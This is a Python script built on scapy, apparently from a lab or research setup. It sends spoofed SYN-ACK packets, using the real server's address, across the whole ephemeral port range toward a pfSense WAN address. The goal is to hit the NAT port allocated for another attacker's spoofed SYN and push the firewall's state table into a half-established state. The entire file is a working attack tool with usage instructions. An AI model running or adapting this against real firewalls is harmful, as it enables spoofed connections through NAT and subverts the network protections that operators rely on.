#!/usr/bin/env python3
"""
sweep_nat_port.py - AttackerB's NAT-port brute force driver.

Sprays spoofed SYN-ACK packets (src = real Server, dst = pfSense's WAN
address) across a range of destination ports, trying to land on the one
port pfSense's outbound NAT actually allocated for AttackerA's spoofed SYN.
A single long-lived process, not per-port invocations of spoof_syn.py -
per-process startup overhead makes shelling out per guess too slow to
cover a ~64k port range inside pf's SYN_SENT window.

Usage:
    python3 sweep_nat_port.py --src 10.0.2.10 --dst 10.0.1.1 \
        --sport 4444 --seq 2000 --ack 1001
"""

import argparse
import time
from scapy.all import IP, TCP, send


def main():
    parser = argparse.ArgumentParser(description="Brute-force pfSense's NAT-allocated source port.")
    parser.add_argument("--src", required=True, help="Spoofed source IP (real Server's address)")
    parser.add_argument("--dst", required=True, help="Destination IP (pfSense WAN address)")
    parser.add_argument("--sport", type=int, default=4444, help="Source port (Server's real listening port)")
    parser.add_argument("--port-start", type=int, default=1024, help="First destination port to try")
    parser.add_argument("--port-end", type=int, default=65535, help="Last destination port to try (inclusive)")
    parser.add_argument("--ttl", type=int, default=3, help="IPv4 TTL")
    parser.add_argument("--seq", type=int, default=2000, help="TCP sequence number")
    parser.add_argument("--ack", type=int, default=1001, help="TCP ack number")
    args = parser.parse_args()

    ports = range(args.port_start, args.port_end + 1)
    total = len(ports)
    print(f"[+] Sweeping {total} candidate ports ({args.port_start}-{args.port_end}) "
          f"on {args.dst}, spoofing {args.src}:{args.sport}, ttl={args.ttl}")

    packets = [
        IP(src=args.src, dst=args.dst, ttl=args.ttl) /
        TCP(sport=args.sport, dport=p, flags="SA", seq=args.seq, ack=args.ack)
        for p in ports
    ]

    start = time.time()
    send(packets, verbose=0, inter=0)
    elapsed = time.time() - start

    print(f"[+] Sent {total} packets in {elapsed:.1f}s ({total/elapsed:.0f} pps)")
    print("[+] Sweep complete. Check pfctl -s state on pfSense for ESTABLISHED:SYN_SENT, "
          "then send AttackerA's closing ACK.")


if __name__ == "__main__":
    main()